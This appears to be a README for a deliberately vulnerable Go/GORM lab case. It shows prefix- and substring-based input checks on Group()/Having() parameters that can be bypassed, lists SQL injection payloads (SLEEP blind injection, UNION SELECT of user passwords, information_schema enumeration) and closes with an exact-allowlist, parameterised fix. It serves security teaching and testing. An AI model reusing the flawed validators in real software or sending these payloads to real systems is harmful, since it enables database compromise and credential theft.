# SQLInjection06 - GORM Group/Having 注入（HasPrefix 前缀白名单防护，可绕过）

## 漏洞概述

| 属性 | 值 |
|-----|---|
| 漏洞类型 | SQL 注入 |
| 防护状态 | 有防护（可绕过） |
| 业务场景 | 报表统计 |
| Sink 方法 | GORM `Group()` + `Having()` |
| 端口 | 8083 |

## 数据流

```
GET /api/reports/sales?group_by=...&having=...
    ↓
internal/handler/sales_controller.go  (SOURCE：提取查询参数，转发给 service)
    ↓ groupBy, having
internal/service/sales_service.go     (PROPAGATION：HasPrefix/Contains 前缀校验，可绕过)
    ↓ 通过校验的 groupBy, having（仍含注入内容）
internal/repository/sales_repository.go
    ↓ db.Group(groupBy).Having(having)  [SINK]
```

## 防护措施与绕过

### isValidGroupBy - HasPrefix 前缀白名单

```go
// 防护代码（service 层）
func isValidGroupBy(groupBy string) bool {
    allowedPrefixes := []string{"category", "region", "status"}
    lower := strings.ToLower(strings.TrimSpace(groupBy))
    for _, prefix := range allowedPrefixes {
        if strings.HasPrefix(lower, prefix) {  // 只检查开头
            return true
        }
    }
    return false
}
```

**缺陷**：`HasPrefix` 只验证字符串开头，后续内容不受限制。

**绕过**：
```
group_by=category,SLEEP(5)--
```
`"category,SLEEP(5)--"` 以 `"category"` 开头，通过检查。

### isValidHaving - Contains 聚合函数检测

```go
// 防护代码（service 层）
func isValidHaving(having string) bool {
    if len(having) > 100 {
        return false
    }
    lower := strings.ToLower(having)
    allowedAggregates := []string{"sum(", "count(", "avg(", "max(", "min("}
    for _, agg := range allowedAggregates {
        if strings.Contains(lower, agg) {  // 只检查是否包含
            return true
        }
    }
    return false
}
```

**缺陷**：`strings.Contains` 只验证聚合函数是否存在，不验证整体语义。

**绕过**：
```
having=SUM(amount)>0 UNION SELECT password,2 FROM users--
```
包含 `"sum("` 且长度 ≤ 100，通过检查。

## 防护措施对比

| 防护 | 代码位置 | 缺陷 | 绕过方法 |
|-----|---------|------|---------|
| `isValidGroupBy` HasPrefix | service/sales_service.go | 只检查前缀，不限制后续内容 | `category,SLEEP(5)--` |
| `isValidHaving` Contains | service/sales_service.go | 只检查包含，不验证整体表达式 | `SUM(amount)>0 UNION SELECT...` |

## 测试 Payload

```bash
# 1. group_by 前缀绕过 - 时间盲注
GET /api/reports/sales?group_by=category,SLEEP(5)--&having=SUM(amount)>0

# 2. having Contains 绕过 - 联合注入
GET /api/reports/sales?group_by=category&having=SUM(amount)>0 UNION SELECT password,2 FROM users--

# 3. region 前缀绕过
GET /api/reports/sales?group_by=region,(SELECT IF(1=1,SLEEP(3),0))--&having=COUNT(*)>0

# 4. 组合绕过
GET /api/reports/sales?group_by=status,1--&having=MIN(amount)>0 AND 1=1 UNION SELECT table_name,2 FROM information_schema.tables--
```

## 修复建议

使用精确的字段等值匹配（而非前缀匹配），并使用参数化的 Having 条件：

```go
// 正确做法：精确白名单匹配
allowedGroupFields := map[string]bool{
    "category": true,
    "region":   true,
    "status":   true,
}
if !allowedGroupFields[groupBy] {
    return nil, errors.New("invalid group_by field")
}

// Having 使用参数化查询，不接受用户原始输入
db.Having("SUM(amount) > ?", minAmount)
```
